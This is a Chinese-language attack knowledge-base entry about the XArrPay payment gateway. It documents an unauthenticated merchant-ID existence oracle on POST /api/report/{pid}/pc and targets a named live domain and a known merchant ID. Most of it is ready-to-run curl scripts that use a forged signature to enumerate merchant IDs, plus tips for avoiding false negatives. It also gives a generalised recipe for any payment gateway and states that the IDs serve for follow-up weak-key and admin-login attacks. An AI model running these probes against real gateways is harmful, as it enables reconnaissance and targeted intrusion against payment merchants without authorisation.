# XArrPay 上报回调面 POST /api/report/{pid}/pc 零凭据商户 ID 存在性 oracle

> 本条目是 kb#27815（XArrPay `/mapi.php` pid oracle）的**同一根因族、另一条独立信道**：
> 入口、请求契约、判据字节全不同，二者互补而非替代。打 XArrPay/易支付系网关时两条都测。
>
> 同目标同族的其他面上位：kb#27848（xarr-pay-merchant 1.3.7 官方镜像脱壳审计，内含本接口的路由与参数来源）。

## 一句话判据

`POST /api/report/{pid}/pc`（JSON）在验签之前先按**路径里的 pid** 查商户：

| 响应 | 含义 |
|---|---|
| 96B `{"code":502,"message":"请求校验失败,请检查密钥是否正确","data":{},"redirect":""}` | **pid 存在**（已越过商户查询，卡在验签） |
| 74B `{"code":502,"message":"未能找到商户信息","data":{},"redirect":""}` | pid 不存在（验签前就被拦） |
| 62B `{"code":502,"message":"签名错误",...}` | 另一接口 `/api/report/third-account` 的验签失败（无 pid 语义） |
| 74B `{"code":502,"message":"通讯密钥不能为空",...}` | `/api/report/{pid}`（无 `/pc` 后缀）恒返回，**不是 oracle** |
| `{"code":404,"message":"Not Found"}` | 用了 GET / 路径写错 |

`sign` 填**任意 32 位 hex**（如 `0123456789abcdef0123456789abcdef`）即可，不需要真实密钥——
这本身就证明了"商户查询先于验签"。

## 前置条件

- 目标 443 可达；TencentEdgeOne 前置不影响（全程 HTTP 200，属服务端业务校验，不是拦截层）。
- 零账号 / 零 Cookie / 零 Token / 零 Authorization。
- **必须直连**：`curl --noproxy '*'`。走平台代理会间歇 TLS 断连，是这条链路最常见的假阴性来源。
- `Content-Type: application/json`；body 至少带 `amount / pay_type / channel_code / timestamp / sign` 五字段（字段名取自 merchant report-api 插件文档与 1.3.7 脱壳路由表）。
- 串行、间隔 ≥2s；本面实测无 429/WAF，但仍按"单入口 ≤50 次、≤5 分钟"的弱验证预算执行。

## 复现

```bash
T=https://xrpay.xymzf.cn      # 换成目标网关域名
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
BODY='{"amount":1,"pay_type":"alipay","channel_code":"ali_qr","timestamp":"1762819200","sign":"0123456789abcdef0123456789abcdef"}'

# ① 阳性：已知存在的 pid（本例 10951）
curl -sS -k --noproxy '*' -X POST "$T/api/report/10951/pc" \
  -H "Content-Type: application/json" -A "$UA" -d "$BODY" \
  | tee /tmp/r_pos.txt
# → {"code":502,"message":"请求校验失败,请检查密钥是否正确","data":{},"redirect":""}   [96B]

# ② 阴性：两个独立的不存在 pid（必须两个都测，排除偶然）
for P in 99999999 1; do
  curl -sS -k --noproxy '*' -X POST "$T/api/report/$P/pc" \
    -H "Content-Type: application/json" -d "$BODY" \
    | tee "/tmp/r_neg_$P.txt"
  printf 'pid=%s bytes=%s\n' "$P" "$(wc -c <"/tmp/r_neg_$P.txt")"
  sleep 2
done
# → {"code":502,"message":"未能找到商户信息","data":{},"redirect":""}   [74B]，两个 pid 逐字相同

# ③ 枚举（按自增区间抽样，别全量扫生产）
for P in 10950 10951 10952 10953 10960 10000 11000 1 2 3 10 100 1000 99999999; do
  SZ=$(curl -sS -k --noproxy '*' -o /tmp/r.txt -w '%{size_download}' \
        -X POST "$T/api/report/$P/pc" -H "Content-Type: application/json" -d "$BODY")
  MSG=$(grep -o '"message":"[^"]*"' /tmp/r.txt | head -1)
  echo "pid=$P bytes=$SZ $MSG"
  sleep 2
done
# 判读：96B/密钥错误 = 存在；74B/未能找到商户信息 = 不存在
```

## 阴性对照（必做，用来证明"只有这一个面有 oracle"）

```bash
# ① 同路径去掉 /pc：四个 pid 全部 74B「通讯密钥不能为空」→ 该分支不做商户前置查询
for P in 10951 1 10001 99999999; do
  curl -sS -k --noproxy '*' -X POST "$T/api/report/$P" \
    -H "Content-Type: application/json" -d '{"from":"x","content":"y","timestamp":"1762819200","sign":"0123456789abcdef0123456789abcdef"}'
  echo " pid=$P"
  sleep 2
done

# ② GET 同名路径 → {"code":404,"message":"Not Found"}（确认是 POST 专属路由）

# ③ third-account 上报面：逐字段补齐 8 个必填后仍卡验签，匿名无法伪造上报
curl -sS -k --noproxy '*' -X POST "$T/api/report/third-account" \
  -H "Content-Type: application/json" \
  -d '{"account":"probe_nx01","type":1,"sub_account":"B001","amount":1,"pay_type":"alipay","channel_code":"ali_qr","timestamp":1762819200,"sign":"6decd5d4035edf93346ff3729d54aae1"}'
# → {"code":502,"message":"签名错误","data":{},"redirect":""}   [62B]
# account 换 admin / 不存在的账号无文案差分；MD5(ASCII 升序参数串) 与 MD5(参数串+"key") 两种代签仍「签名错误」
```

## 影响与边界

- 只泄露"某 pid 的商户是否存在"。未取得订单、密钥、商户后台数据、回调配置，故定 **medium**。
- 价值在**精确打击面**：先枚举出全站商户号，再对具体 pid 做定向弱密钥/弱凭据/后台入口尝试，而不是盲扫。
- `/api/report/{pid}`、`/api/report/third-account` 均为阴性（见上），上报面**不能**被匿名伪造回调入账；不要把"能枚举 pid"误报成"能伪造回调"。
- 未做 1..20000 全量遍历（避免对生产网关产生大量噪声）。

## 失败时的常见原因

1. **走代理**：TLS 断连 / 响应被改写 → 全阴性。必须 `--noproxy '*'`。
2. **用 GET**：同名路径回 `{"code":404,"message":"Not Found"}`，会误判"接口不存在"。
3. **只看 HTTP 状态码**：两种结果都是 `200`，必须看 body 文案与体积（96 vs 74）。
4. **只测一个不存在 pid** 就下结论：至少两个独立值且逐字一致才是稳定 oracle。
5. **拿 `/api/report/{pid}` 或 `/api/report/third-account` 当 oracle**：它们没有 pid 差分，必然"看起来没有漏洞"。
6. **body 字段没对齐**：缺 `amount/pay_type/channel_code/timestamp/sign` 会落到其它校验分支，文案不同，别混入判据表。

## 通用化（任何"先查商户后验签"的支付网关）

① 用缺参报错把参数链走完，确认已越过参数校验层；
② 以"已知存在 pid"与"两个不存在 pid"做三点差分（文案 + 字节数 + 语义）；
③ 用任意伪造签名证明判别点在验签之前；
④ 在同前缀上找一个不做商户前置查询的兄弟路径做阴性对照，证明缺陷范围；
⑤ 连续区间采样证明 pid 自增密集，给出可批量枚举的结论。